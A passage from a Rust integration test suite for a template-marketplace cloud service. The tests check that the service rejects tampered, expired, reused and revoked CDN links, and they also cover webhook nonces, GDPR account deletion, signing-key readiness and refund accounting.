            "{base}/v1/cdn/templates/{paid_id}/1.0.0?exp={exp}&uid={other_uid}&n={nonce}&sig={sig}"
        );
        let rebound_resp = client.get(&rebound).send().await.unwrap();
        assert_eq!(
            rebound_resp.status(),
            StatusCode::UNAUTHORIZED,
            "uid rebinding must fail closed"
        );

        // Missing nonce → fail closed.
        let missing_n = format!(
            "{base}/v1/cdn/templates/{paid_id}/1.0.0?exp={exp}&uid={buyer_uid}&sig={sig}"
        );
        let missing_resp = client.get(&missing_n).send().await.unwrap();
        assert_eq!(
            missing_resp.status(),
            StatusCode::UNAUTHORIZED,
            "missing nonce must fail closed"
        );

        // Empty nonce → fail closed.
        let empty_n = format!(
            "{base}/v1/cdn/templates/{paid_id}/1.0.0?exp={exp}&uid={buyer_uid}&n=&sig={sig}"
        );
        let empty_resp = client.get(&empty_n).send().await.unwrap();
        assert_eq!(
            empty_resp.status(),
            StatusCode::UNAUTHORIZED,
            "empty nonce must fail closed"
        );

        // Legacy message shape (no uid+nonce) even with valid HMAC → fail closed.
        let legacy_exp = (Utc::now() + chrono::Duration::seconds(120)).timestamp();
        let legacy_msg = format!("{paid_id}|1.0.0|{legacy_exp}");
        let legacy_sig_b64 = crate::sign_hmac_b64(&state.cdn_hmac_secret, legacy_msg.as_bytes());
        let legacy_sig = {
            use base64::{engine::general_purpose::URL_SAFE_NO_PAD, Engine as _};
            URL_SAFE_NO_PAD.encode(legacy_sig_b64.as_bytes())
        };
        let legacy = format!(
            "{base}/v1/cdn/templates/{paid_id}/1.0.0?exp={legacy_exp}&sig={legacy_sig}"
        );
        let legacy_resp = client.get(&legacy).send().await.unwrap();
        assert_eq!(
            legacy_resp.status(),
            StatusCode::UNAUTHORIZED,
            "legacy CDN URL without nonce must fail closed"
        );

        // Expired bound URL → fail closed.
        let past_exp = Utc::now().timestamp() - 30;
        let past_nonce = "n_expired_bound";
        let past_msg =
            crate::templates::cdn_auth_message(&paid_id, "1.0.0", past_exp, &buyer_uid, past_nonce);
        let past_sig_b64 = crate::sign_hmac_b64(&state.cdn_hmac_secret, past_msg.as_bytes());
        let past_sig = {
            use base64::{engine::general_purpose::URL_SAFE_NO_PAD, Engine as _};
            URL_SAFE_NO_PAD.encode(past_sig_b64.as_bytes())
        };
        let expired = format!(
            "{base}/v1/cdn/templates/{paid_id}/1.0.0?exp={past_exp}&uid={buyer_uid}&n={past_nonce}&sig={past_sig}"
        );
        let expired_resp = client.get(&expired).send().await.unwrap();
        assert_eq!(
            expired_resp.status(),
            StatusCode::UNAUTHORIZED,
            "expired CDN URL must fail closed"
        );

        // Fresh acquire for other granted? other is not granted — buyer second acquire still ok.
        let acq2: serde_json::Value = client
            .post(format!("{base}/v1/templates/{paid_id}/acquire"))
            .bearer_auth(&buyer_tok)
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        let ok2 = client
            .get(format!("{base}{}", acq2["download_url"].as_str().unwrap()))
            .send()
            .await
            .unwrap();
        assert_eq!(ok2.status(), StatusCode::OK);

        // PUB-09-CDN: one-time nonce — reusing the already-consumed first URL must fail.
        let reuse = client
            .get(format!("{base}{download_path}"))
            .send()
            .await
            .unwrap();
        assert_eq!(
            reuse.status(),
            StatusCode::UNAUTHORIZED,
            "PUB-09-CDN: consumed CDN nonce must not download again"
        );

        handle.abort();
    }

    #[tokio::test]
    async fn pub09_tx_webhook_failure_does_not_burn_nonce() {
        let (_dir, state, base, handle) = spawn_cloud("pub09-tx-nonce").await;
        let grant_sec = state.grant_hmac_secret.clone();
        let client = reqwest::Client::builder().no_proxy().build().unwrap();

        let (_owner_uid, owner_tok) =
            register_and_pay(&client, &base, "owner@pub09tx.test", true).await;
        let (_stu_uid, _stu_tok) = register_and_pay(&client, &base, "stu@pub09tx.test", true).await;

        let pub_resp: serde_json::Value = client
            .post(format!("{base}/v1/templates"))
            .bearer_auth(&owner_tok)
            .json(&serde_json::json!({
                "slug": "pub09-tx-tpl",
                "name": "PUB09 TX",
                "profile": "web",
                "visibility": "designated_paid",
                "version": "1.0.0",
                "tplpkg_b64": B64.encode(make_spec_tplpkg("web", vec![]))
            }))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        let tpl_id = pub_resp["template_id"].as_str().unwrap().to_string();

        let now_ts = Utc::now().timestamp();
        let nonce = "pub09_tx_retry_nonce";
        let bad_body = serde_json::to_vec(&serde_json::json!({
            "grantee_email_or_id": "nobody-not-registered@pub09tx.test"
        }))
        .unwrap();
        let canonical =
            templates::build_grant_webhook_signing_payload(&tpl_id, now_ts, nonce, &bad_body);
        let fail = client
            .post(format!("{base}/v1/templates/{tpl_id}/grants/webhook"))
            .header("X-Wpmmcc-Timestamp", now_ts.to_string())
            .header("X-Wpmmcc-Nonce", nonce)
            .header("X-Wpmmcc-Signature", sign_hmac_b64(&grant_sec, &canonical))
            .header("Content-Type", "application/json")
            .body(bad_body)
            .send()
            .await
            .unwrap();
        assert_eq!(fail.status(), StatusCode::NOT_FOUND);

        // Same nonce must still work once the grantee exists (nonce was not burned).
        let ok_body = serde_json::to_vec(&serde_json::json!({
            "grantee_email_or_id": "stu@pub09tx.test"
        }))
        .unwrap();
        let canonical_ok =
            templates::build_grant_webhook_signing_payload(&tpl_id, now_ts, nonce, &ok_body);
        let ok = client
            .post(format!("{base}/v1/templates/{tpl_id}/grants/webhook"))
            .header("X-Wpmmcc-Timestamp", now_ts.to_string())
            .header("X-Wpmmcc-Nonce", nonce)
            .header("X-Wpmmcc-Signature", sign_hmac_b64(&grant_sec, &canonical_ok))
            .header("Content-Type", "application/json")
            .body(ok_body)
            .send()
            .await
            .unwrap();
        let ok_status = ok.status();
        let ok_body_txt = ok.text().await.unwrap_or_default();
        assert_eq!(
            ok_status,
            StatusCode::OK,
            "PUB-09-TX: retry after grant failure must succeed with same nonce: {ok_body_txt}"
        );

        handle.abort();
    }

    #[tokio::test]
    async fn pub09_cdn_revoke_invalidates_outstanding_url() {
        let (_dir, _state, base, handle) = spawn_cloud("pub09-cdn-revoke").await;
        let client = reqwest::Client::builder().no_proxy().build().unwrap();
        let (_owner_uid, owner_tok) =
            register_and_pay(&client, &base, "owner@pub09cdn.test", true).await;
        let (_buyer_uid, buyer_tok) =
            register_and_pay(&client, &base, "buyer@pub09cdn.test", true).await;

        let pkg = make_spec_tplpkg("web", vec![]);
        let paid_pub: serde_json::Value = client
            .post(format!("{base}/v1/templates"))
            .bearer_auth(&owner_tok)
            .json(&serde_json::json!({
                "slug": "pub09-cdn-revoke",
                "name": "PUB09 CDN Revoke",
                "profile": "web",
                "visibility": "designated_paid",
                "version": "1.0.0",
                "tplpkg_b64": B64.encode(&pkg)
            }))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        let paid_id = paid_pub["template_id"].as_str().unwrap().to_string();
        let _grant: serde_json::Value = client
            .post(format!("{base}/v1/templates/{paid_id}/grants/csv"))
            .bearer_auth(&owner_tok)
            .json(&serde_json::json!({ "csv_text": "email\nbuyer@pub09cdn.test\n" }))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();

        let acq: serde_json::Value = client
            .post(format!("{base}/v1/templates/{paid_id}/acquire"))
            .bearer_auth(&buyer_tok)
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        let download_path = acq["download_url"].as_str().unwrap().to_string();

        let revoke = client
            .post(format!("{base}/v1/templates/{paid_id}/grants/revoke"))
            .bearer_auth(&owner_tok)
            .json(&serde_json::json!({ "email": "buyer@pub09cdn.test" }))
            .send()
            .await
            .unwrap();
        assert_eq!(revoke.status(), StatusCode::OK);

        let blocked = client
            .get(format!("{base}{download_path}"))
            .send()
            .await
            .unwrap();
        assert_eq!(
            blocked.status(),
            StatusCode::UNAUTHORIZED,
            "PUB-09-CDN: revoke must invalidate outstanding CDN URL within TTL"
        );

        handle.abort();
    }

    #[tokio::test]
    async fn p0_12_gdpr_account_export_and_delete_anonymizes_and_invalidates_sessions() {
        let (_dir, state, base, handle) = spawn_cloud("p0-12-gdpr").await;
        let client = reqwest::Client::builder().no_proxy().build().unwrap();

        let (owner_uid, owner_tok) = register_and_pay(&client, &base, "owner@gdpr.test", true).await;
        let (uid, tok) = register_and_pay(&client, &base, "user@gdpr.test", true).await;

        // Add top-up order, owned template, and shared project membership
        let top_chk: serde_json::Value = client
            .post(format!("{base}/v1/billing/checkout"))
            .bearer_auth(&tok)
            .json(&serde_json::json!({ "sku": "relay_topup_1tb_3usd", "provider": "sandbox" }))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        settle_order_internal(&client, &base, top_chk["order_id"].as_str().unwrap(), None).await;

        let tpl_resp: serde_json::Value = client
            .post(format!("{base}/v1/templates"))
            .bearer_auth(&tok)
            .json(&serde_json::json!({
                "slug": "gdpr-user-tpl",
                "name": "GDPR User Template",
                "profile": "web",
                "visibility": "free_public",
                "version": "1.0.0",
                "tplpkg_b64": B64.encode(make_spec_tplpkg("web", vec![]))
            }))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        let tpl_id = tpl_resp["template_id"].as_str().unwrap().to_string();

        let sp_resp: serde_json::Value = client
            .post(format!("{base}/v1/shared-projects"))
            .bearer_auth(&owner_tok)
            .json(&serde_json::json!({ "name": "Owner Collab Space" }))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        let sp_id = sp_resp["shared_project_id"].as_str().unwrap().to_string();
        assert_eq!(
            invite_and_accept_member(&client, &base, &sp_id, &owner_tok, "user@gdpr.test", &tok)
                .await,
            StatusCode::OK
        );

        // 1. Export returns full personal data (and never leaks raw tokens)
        let export: serde_json::Value = client
            .get(format!("{base}/v1/account/export"))
            .bearer_auth(&tok)
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(export["ok"], true);
        assert_eq!(export["profile"]["id"], uid);
        assert_eq!(export["profile"]["email"], "user@gdpr.test");
        assert_eq!(export["sessions"].as_array().unwrap().len(), 1);
        assert!(export["sessions"][0].get("token").is_none());
        assert_eq!(export["membership"]["status"], "active");
        assert_eq!(export["membership_grants"].as_array().unwrap().len(), 1);
        assert_eq!(export["topup_batches"].as_array().unwrap().len(), 1);
        assert_eq!(export["billing_orders"].as_array().unwrap().len(), 2);
        assert_eq!(export["owned_templates"].as_array().unwrap().len(), 1);
        assert_eq!(export["shared_projects"].as_array().unwrap().len(), 1);
        assert_eq!(export["shared_projects"][0]["owner_user_id"], owner_uid);

        // 2. Wrong password -> 401
        let bad_del = client
            .post(format!("{base}/v1/account/delete"))
            .bearer_auth(&tok)
            .json(&serde_json::json!({ "password": "wrong_password" }))
            .send()
            .await
            .unwrap();
        assert_eq!(bad_del.status(), StatusCode::UNAUTHORIZED);

        // 3. Correct password on DELETE /v1/account succeeds
        let ok_del = client
            .delete(format!("{base}/v1/account"))
            .bearer_auth(&tok)
            .json(&serde_json::json!({ "password": "password123", "confirm": "DELETE" }))
            .send()
            .await
            .unwrap();
        assert_eq!(ok_del.status(), StatusCode::OK);
        let del_json: serde_json::Value = ok_del.json().await.unwrap();
        assert_eq!(del_json["ok"], true);
        assert_eq!(del_json["deleted"], true);
        assert_eq!(del_json["user_id"], uid);

        // 4. Existing session is invalidated (401) and re-login fails (401)
        let me_after = client
            .get(format!("{base}/v1/me"))
            .bearer_auth(&tok)
            .send()
            .await
            .unwrap();
        assert_eq!(me_after.status(), StatusCode::UNAUTHORIZED);

        let login_after = client
            .post(format!("{base}/v1/auth/login"))
            .json(&serde_json::json!({
                "email": "user@gdpr.test",
                "password": "password123"
            }))
            .send()
            .await
            .unwrap();
        assert_eq!(login_after.status(), StatusCode::UNAUTHORIZED);

        // 5. Verify DB anonymization, quota zeroing, member removal, template suspension & audit log
        {
            let conn = state.db.conn.lock().unwrap();
            let (email, pw_hash, status): (String, String, String) = conn
                .query_row(
                    "SELECT email, password_hash, status FROM users WHERE id = ?1",
                    params![uid],
                    |r| Ok((r.get(0)?, r.get(1)?, r.get(2)?)),
                )
                .unwrap();
            assert_eq!(email, format!("deleted_{uid}@deleted.invalid"));
            assert_eq!(pw_hash, "!ACCOUNT_DELETED!");
            assert_eq!(status, "deleted");

            let (inc, top): (i64, i64) = conn
                .query_row(
                    "SELECT included_remaining_bytes, topup_remaining_bytes FROM relay_quotas WHERE user_id = ?1",
                    params![uid],
                    |r| Ok((r.get(0)?, r.get(1)?)),
                )
                .unwrap();
            assert_eq!(inc, 0);
            assert_eq!(top, 0);

            let tpl_status: String = conn
                .query_row(
                    "SELECT status FROM templates WHERE id = ?1",
                    params![tpl_id],
                    |r| r.get(0),
                )
                .unwrap();
            assert_eq!(tpl_status, "suspended");

            let mem_cnt: i64 = conn
                .query_row(
                    "SELECT COUNT(*) FROM shared_project_members WHERE shared_project_id = ?1 AND user_id = ?2",
                    params![sp_id, uid],
                    |r| r.get(0),
                )
                .unwrap();
            assert_eq!(mem_cnt, 0);

            let epoch: i64 = conn
                .query_row(
                    "SELECT key_epoch FROM shared_projects WHERE id = ?1",
                    params![sp_id],
                    |r| r.get(0),
                )
                .unwrap();
            assert_eq!(epoch, 2);

            let audit_cnt: i64 = conn
                .query_row(
                    "SELECT COUNT(*) FROM admin_audit_logs WHERE action = 'account.delete' AND target_id = ?1",
                    params![uid],
                    |r| r.get(0),
                )
                .unwrap();
            assert_eq!(audit_cnt, 1);
        }

        // Also test POST /v1/account/delete route works identically
        let (uid3, tok3) = register_and_pay(&client, &base, "postdel@gdpr.test", false).await;
        let post_del = client
            .post(format!("{base}/v1/account/delete"))
            .bearer_auth(&tok3)
            .json(&serde_json::json!({ "password": "password123" }))
            .send()
            .await
            .unwrap();
        assert_eq!(post_del.status(), StatusCode::OK);
        let post_del_json: serde_json::Value = post_del.json().await.unwrap();
        assert_eq!(post_del_json["deleted"], true);
        assert_eq!(post_del_json["user_id"], uid3);

        handle.abort();
    }

    #[test]
    fn stripe_webhook_secret_production_readiness_check() {
        let dir = TempDir::new("stripe-whsec-prod-check");
        let db = CloudDb::open(&dir.0.join("cloud.sqlite")).unwrap();
        let base_state = CloudState::new(
            db,
            dir.0.join("storage"),
            "strong_billing_secret_123456".into(),
            "strong_internal_secret_123456".into(),
            "strong_cdn_secret_123456".into(),
            "strong_admin_secret_123456".into(),
        )
        .unwrap()
        .with_grant_hmac_secret("strong_grant_secret_123456".into())
        .with_stripe_config(None, None)
        .with_stripe_webhook_secret(None);

        let base_ready = base_state.clone().with_signing_keys_marked_from_env();
        // Neither STRIPE_SECRET_KEY nor STRIPE_WEBHOOK_SECRET configured -> OK
        assert!(base_ready
            .validate_production_readiness_with_flags("0.0.0.0:8787", Some("production"), false)
            .is_ok());

        // STRIPE_SECRET_KEY configured without STRIPE_WEBHOOK_SECRET -> Err in production
        let missing_whsec = base_ready
            .clone()
            .with_stripe_config(Some("sk_live_test_1234567890".into()), None)
            .with_stripe_webhook_secret(None);
        let err = missing_whsec
            .validate_production_readiness_with_flags("0.0.0.0:8787", Some("production"), false)
            .expect_err(
                "production mode must reject STRIPE_SECRET_KEY without STRIPE_WEBHOOK_SECRET",
            );
        assert!(err.contains("STRIPE_WEBHOOK_SECRET"), "unexpected err: {err}");

        // Placeholder REPLACE_WITH_* STRIPE_WEBHOOK_SECRET -> Err in production
        let placeholder_whsec = base_ready
            .clone()
            .with_stripe_config(Some("sk_live_test_1234567890".into()), None)
            .with_stripe_webhook_secret(Some("REPLACE_WITH_STRIPE_WHSEC".into()));
        assert!(placeholder_whsec
            .validate_production_readiness_with_flags("0.0.0.0:8787", Some("production"), false)
            .is_err());

        // Non-production loopback mode allows missing STRIPE_WEBHOOK_SECRET
        assert!(missing_whsec
            .validate_production_readiness_with_flags("127.0.0.1:8787", None, false)
            .is_ok());

        // Both STRIPE_SECRET_KEY and valid STRIPE_WEBHOOK_SECRET configured -> OK
        let both_set = base_ready
            .with_stripe_config(Some("sk_live_test_1234567890".into()), None)
            .with_stripe_webhook_secret(Some("whsec_live_1234567890abcdef".into()));
        assert!(both_set
            .validate_production_readiness_with_flags("0.0.0.0:8787", Some("production"), false)
            .is_ok());
    }

    #[test]
    fn pub06_production_requires_distinct_template_and_registry_keys() {
        let dir = TempDir::new("pub06-prod-keys");
        let db = CloudDb::open(&dir.0.join("cloud.sqlite")).unwrap();
        let state = CloudState::new(
            db,
            dir.0.join("storage"),
            "strong_billing_secret_123456".into(),
            "strong_internal_secret_123456".into(),
            "strong_cdn_secret_123456".into(),
            "strong_admin_secret_123456".into(),
        )
        .unwrap()
        .with_grant_hmac_secret("strong_grant_secret_123456".into());

        assert_ne!(state.template_public_key_b64(), state.relay_public_key_b64());
        assert_ne!(state.template_public_key_b64(), state.registry_public_key_b64());
        assert_ne!(state.relay_public_key_b64(), state.registry_public_key_b64());
        assert_ne!(
            state.official_template_public_key_b64(),
            state.template_public_key_b64()
        );
        assert_ne!(
            state.official_template_public_key_b64(),
            state.registry_public_key_b64()
        );
        assert_ne!(
            state.official_template_public_key_b64(),
            state.relay_public_key_b64()
        );

        let err = state
            .validate_production_readiness_with_flags("0.0.0.0:8787", Some("production"), false)
            .expect_err("missing WPMMCC_TEMPLATE_* must fail closed");
        assert!(
            err.contains("WPMMCC_TEMPLATE_SIGNING"),
            "unexpected err: {err}"
        );

        assert!(state
            .with_signing_keys_marked_from_env()
            .validate_production_readiness_with_flags("0.0.0.0:8787", Some("production"), false)
            .is_ok());
    }

    #[test]
    fn pub05_official_and_community_keys_cross_verify_fail_closed() {
        let dir = TempDir::new("pub05-cross-key");
        let db = CloudDb::open(&dir.0.join("cloud.sqlite")).unwrap();
        let state = CloudState::new(
            db,
            dir.0.join("storage"),
            "bill_sec".into(),
            "internal_sec".into(),
            "cdn_sec".into(),
            "admin_sec".into(),
        )
        .unwrap();

        let tpl_id = "tpl_cross_key";
        let version = "2.0.0";
        let sha = "0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef";
        let owner = "user_owner";
        let visibility = "free_public";

        let official_sig = state.sign_template_package_v2_1(
            tpl_id, version, sha, true, owner, visibility,
        );
        let community_sig = state.sign_template_package_v2_1(
            tpl_id, version, sha, false, owner, visibility,
        );
        let official_pub = state.official_template_public_key_b64();
        let community_pub = state.template_public_key_b64();
        assert_ne!(official_pub, community_pub);
        assert_eq!(
            state.package_signing_public_key_b64(true),
            official_pub
        );
        assert_eq!(
            state.package_signing_public_key_b64(false),
            community_pub
        );

        assert_eq!(
            verify_cloud_tpl_package_signature_v2_1(
                &official_pub,
                tpl_id,
                version,
                sha,
                &official_sig,
                true,
                owner,
                visibility,
            ),
            Ok(true)
        );
        assert_eq!(
            verify_cloud_tpl_package_signature_v2_1(
                &community_pub,
                tpl_id,
                version,
                sha,
                &community_sig,
                false,
                owner,
                visibility,
            ),
            Ok(false)
        );

        // Cross-key verify must fail-closed.
        assert!(
            verify_cloud_tpl_package_signature_v2_1(
                &community_pub,
                tpl_id,
                version,
                sha,
                &official_sig,
                true,
                owner,
                visibility,
            )
            .is_err(),
            "official sig must not verify under community TEMPLATE pubkey"
        );
        assert!(
            verify_cloud_tpl_package_signature_v2_1(
                &official_pub,
                tpl_id,
                version,
                sha,
                &community_sig,
                false,
                owner,
                visibility,
            )
            .is_err(),
            "community sig must not verify under official pubkey"
        );

        // Dev auto-gen should have created a distinct official key file at 0600.
        let official_path = dir.0.join("storage/cloud-official-template-ed25519.pkcs8");
        assert!(official_path.is_file(), "dev auto-gen official key missing");
        #[cfg(unix)]
        {
            use std::os::unix::fs::PermissionsExt;
            let mode = fs::metadata(&official_path).unwrap().permissions().mode() & 0o777;
            assert_eq!(mode, 0o600, "official key file must be 0600, got {mode:#o}");
        }
    }

    #[test]
    fn pub05_production_requires_official_key_and_rejects_collision() {
        let dir = TempDir::new("pub05-prod-official");
        let db = CloudDb::open(&dir.0.join("cloud.sqlite")).unwrap();
        let mut state = CloudState::new(
            db,
            dir.0.join("storage"),
            "strong_billing_secret_123456".into(),
            "strong_internal_secret_123456".into(),
            "strong_cdn_secret_123456".into(),
            "strong_admin_secret_123456".into(),
        )
        .unwrap()
        .with_grant_hmac_secret("strong_grant_secret_123456".into());

        // TEMPLATE + REGISTRY marked, but official still auto-gen → fail closed.
        state.template_signing_key_from_env = true;
        state.registry_signing_key_from_env = true;
        state.official_template_signing_key_from_env = false;
        let err = state
            .validate_production_readiness_with_flags("0.0.0.0:8787", Some("production"), false)
            .expect_err("missing official TEMPLATE signing key must fail closed");
        assert!(
            err.contains("WPMMCC_OFFICIAL_TEMPLATE_SIGNING"),
            "unexpected err: {err}"
        );

        // Force official pubkey to collide with community TEMPLATE → fail closed.
        state.official_template_signing_key = state.template_signing_key.clone();
        state.official_template_signing_key_from_env = true;
        let collide = state
            .validate_production_readiness_with_flags("0.0.0.0:8787", Some("production"), false)
            .expect_err("official/community pubkey collision must fail closed");
        assert!(
            collide.contains("官方模板") && collide.contains("社区模板"),
            "unexpected collision err: {collide}"
        );
    }

    #[tokio::test]
    async fn r11_legacy_unprefixed_cumulative_refund_keys_not_double_counted() {
        let dir = TempDir::new("r11-legacy-cum-keys");
        let db_path = dir.0.join("cloud.sqlite");
        let now_str = Utc::now().to_rfc3339();
        let exp_str = (Utc::now() + chrono::Duration::days(365)).to_rfc3339();

        // Part A: Pre-upgrade DB with unprefixed `stripe_evt:*` / `stripe_ch:*` cumulative snapshots
        // (including a duplicate where both legacy and `stripe_cum:` exist) is normalized by 0007 on reopen.
        {
            let db0 = CloudDb::open(&db_path).unwrap();
            let conn = db0.conn.lock().unwrap();
            let pw = auth::hash_password("password123").unwrap();
            conn.execute(
                "INSERT INTO users (id, email, password_hash, email_verified, status, role, created_at)
                 VALUES ('usr_r11_upg', 'r11upg@pay.test', ?1, 1, 'active', 'user', ?2)",
                params![pw, now_str],
            )
            .unwrap();
            conn.execute(
                "INSERT INTO memberships (user_id, status, expires_at, updated_at)
                 VALUES ('usr_r11_upg', 'active', ?1, ?2)",
                params![exp_str, now_str],
            )
            .unwrap();
            conn.execute(
                "INSERT INTO relay_quotas (user_id, included_remaining_bytes, topup_remaining_bytes, total_used_bytes, updated_at)
                 VALUES ('usr_r11_upg', ?1, 0, 0, ?2)",
                params![db::ONE_TB_BYTES, now_str],
            )
            .unwrap();
            conn.execute(
                "INSERT INTO billing_orders (order_id, user_id, sku, amount_cents, currency, refunded_amount_cents, status, provider, provider_trade_no, created_at, paid_at)
                 VALUES ('ord_r11_upg', 'usr_r11_upg', 'membership_annual_15usd', 1500, 'USD', 800, 'paid', 'stripe', 'pi_r11_upg', ?1, ?1)",
                params![now_str],
            )
            .unwrap();
            conn.execute(
                "INSERT INTO membership_grants (grant_id, user_id, order_id, days, included_bytes, included_remaining_bytes, status, granted_at, revoked_at)
                 VALUES ('mgr_r11_upg', 'usr_r11_upg', 'ord_r11_upg', 365, ?1, ?1, 'active', ?2, NULL)",
                params![db::ONE_TB_BYTES, now_str],
            )
            .unwrap();
            // Legacy unprefixed cumulative keys + an already-prefixed collision key
            conn.execute(
                "INSERT INTO billing_refund_events (refund_key, order_id, amount_cents, created_at)
                 VALUES ('stripe_evt:evt_pre_upg_1', 'ord_r11_upg', 800, ?1)",
                params![now_str],
            )
            .unwrap();
            conn.execute(
                "INSERT INTO billing_refund_events (refund_key, order_id, amount_cents, created_at)
                 VALUES ('stripe_ch:ord_r11_upg:re_1:800', 'ord_r11_upg', 800, ?1)",
                params![now_str],
            )
            .unwrap();
            conn.execute(
                "INSERT INTO billing_refund_events (refund_key, order_id, amount_cents, created_at)
                 VALUES ('stripe_cum:stripe_evt:evt_pre_upg_1', 'ord_r11_upg', 800, ?1)",
                params![now_str],
            )
            .unwrap();
        }

        // Reopen triggers 0007 normalization without PK violation
        let db_reopened = CloudDb::open(&db_path).unwrap();
        {
            let conn = db_reopened.conn.lock().unwrap();
            let unprefixed_cnt: i64 = conn
                .query_row(
                    "SELECT COUNT(*) FROM billing_refund_events
                     WHERE refund_key LIKE 'stripe_evt:%' OR refund_key LIKE 'stripe_ch:%'",
                    [],
                    |r| r.get(0),
                )
                .unwrap();
            assert_eq!(unprefixed_cnt, 0, "0007 must normalize all legacy cumulative keys");
            let prefixed_cnt: i64 = conn
                .query_row(
                    "SELECT COUNT(*) FROM billing_refund_events
                     WHERE order_id = 'ord_r11_upg' AND refund_key LIKE 'stripe_cum:%'",
                    [],
                    |r| r.get(0),
                )
                .unwrap();
            assert_eq!(prefixed_cnt, 2);
        }

        let state = CloudState::new(
            db_reopened,
            dir.0.join("storage"),
            "bill_sec".into(),
            "internal_sec".into(),
            "cdn_sec".into(),
            "admin_sec".into(),
        )
        .unwrap()
        .with_allow_mock_checkout_fallback(true);
        let state_ref = state.clone();
        let (base, handle) = spawn_cloud_with_state(state).await;
        let client = reqwest::Client::builder().no_proxy().build().unwrap();
        let now_ts = Utc::now().timestamp();

        // Subsequent itemized refund.updated (800 cents) for upgraded order MUST NOT double-count to 1600!
        let ref_upg_1 = serde_json::to_vec(&serde_json::json!({
            "id": "evt_r11_upg_ref1",
            "type": "refund.updated",
            "data": {
                "object": {
                    "id": "re_r11_upg_1",
                    "status": "succeeded",
                    "amount": 800,
                    "payment_intent": "pi_r11_upg"
                }
            }
        }))
        .unwrap();
        let resp_upg_1: serde_json::Value = client
            .post(format!("{base}/v1/billing/webhook/stripe"))
            .header("Stripe-Signature", stripe_sign_header("bill_sec", now_ts, &ref_upg_1))
            .header("Content-Type", "application/json")
            .body(ref_upg_1)
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(resp_upg_1["action"], "partially_refunded");

        // Part B: Even WITHOUT 0007 migration having run (direct unprefixed `stripe_evt:*` / `stripe_ch:*`
        // rows present at query time), SQL aggregation MUST treat them as cumulative floor, NOT itemized sum!
        let (_uid_b, tok_b) = register_and_pay(&client, &base, "r11live@pay.test", false).await;
        let chk_b: serde_json::Value = client
            .post(format!("{base}/v1/billing/checkout"))
            .bearer_auth(&tok_b)
            .json(&serde_json::json!({ "sku": "membership_annual_15usd", "provider": "stripe" }))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        let ord_b = chk_b["order_id"].as_str().unwrap().to_string();
        settle_order_internal(&client, &base, &ord_b, Some("pi_r11_live")).await;

        {
            let conn = state_ref.db.conn.lock().unwrap();
            conn.execute(
                "INSERT INTO billing_refund_events (refund_key, order_id, amount_cents, created_at)
                 VALUES ('stripe_evt:evt_live_legacy_1', ?1, 800, ?2)",
                params![ord_b, now_str],
            )
            .unwrap();
            conn.execute(
                "INSERT INTO billing_refund_events (refund_key, order_id, amount_cents, created_at)
                 VALUES (?1, ?2, 800, ?3)",
                params![format!("stripe_ch:{ord_b}:re_live_1:800"), ord_b, now_str],
            )
            .unwrap();
        }

        // First refund.updated (800) must stay partially_refunded (max(800, 800) = 800 < 1500)
        let ref_live_1 = serde_json::to_vec(&serde_json::json!({
            "id": "evt_r11_live_ref1",
            "type": "refund.updated",
            "data": {
                "object": {
                    "id": "re_r11_live_1",
                    "status": "succeeded",
                    "amount": 800,
                    "payment_intent": "pi_r11_live"
                }
            }
        }))
        .unwrap();
        let r1: serde_json::Value = client
            .post(format!("{base}/v1/billing/webhook/stripe"))
            .header("Stripe-Signature", stripe_sign_header("bill_sec", now_ts, &ref_live_1))
            .header("Content-Type", "application/json")
            .body(ref_live_1)
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(r1["action"], "partially_refunded");

        let me_mid: serde_json::Value = client
            .get(format!("{base}/v1/me"))
            .bearer_auth(&tok_b)
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(me_mid["is_paid_member"], true);

        // Second distinct refund.updated (700) brings itemized sum to 1500 -> full refund & revocation
        let ref_live_2 = serde_json::to_vec(&serde_json::json!({
            "id": "evt_r11_live_ref2",
            "type": "refund.updated",
            "data": {
                "object": {
                    "id": "re_r11_live_2",
                    "status": "succeeded",
                    "amount": 700,
                    "payment_intent": "pi_r11_live"
                }
            }
        }))
        .unwrap();
        let r2: serde_json::Value = client
            .post(format!("{base}/v1/billing/webhook/stripe"))
            .header("Stripe-Signature", stripe_sign_header("bill_sec", now_ts, &ref_live_2))
            .header("Content-Type", "application/json")
            .body(ref_live_2)
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(r2["action"], "refunded");

        let me_done: serde_json::Value = client
            .get(format!("{base}/v1/me"))
            .bearer_auth(&tok_b)
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(me_done["is_paid_member"], false);

        handle.abort();
    }

    #[tokio::test]
    async fn r10_multi_order_legacy_backfill_refund_preserves_remaining_order() {
        let dir = TempDir::new("r10-multi-order-legacy");
        let db_path = dir.0.join("cloud.sqlite");
        let now = Utc::now();
        let now_str = now.to_rfc3339();
        let earlier_str = (now - chrono::Duration::days(10)).to_rfc3339();
        let exp_730 = (now + chrono::Duration::days(730)).to_rfc3339();

        // Simulate a DB containing TWO multi-order legacy users:
        // 1) `usr_fresh`: pre-0004 user with 2 annual membership orders (730d / 2TB) & 2 topup orders (2TB),
        //    and NO membership_grants / quota_topup_batches rows yet.
        // 2) `usr_buggy0006`: already-migrated DB under buggy 0006 where `mgr_legacy_*` (730d / 2TB)
        //    and `bat_legacy_*` (2TB) were erroneously bound to `ord_bug_m2` / `ord_bug_t2`!
        {
            let db0 = CloudDb::open(&db_path).unwrap();
            let conn = db0.conn.lock().unwrap();
            let pw = auth::hash_password("password123").unwrap();

            for (uid, email) in [
                ("usr_fresh", "fresh@r10multi.test"),
                ("usr_buggy0006", "buggy@r10multi.test"),
            ] {
                conn.execute(
                    "INSERT INTO users (id, email, password_hash, email_verified, status, role, created_at)
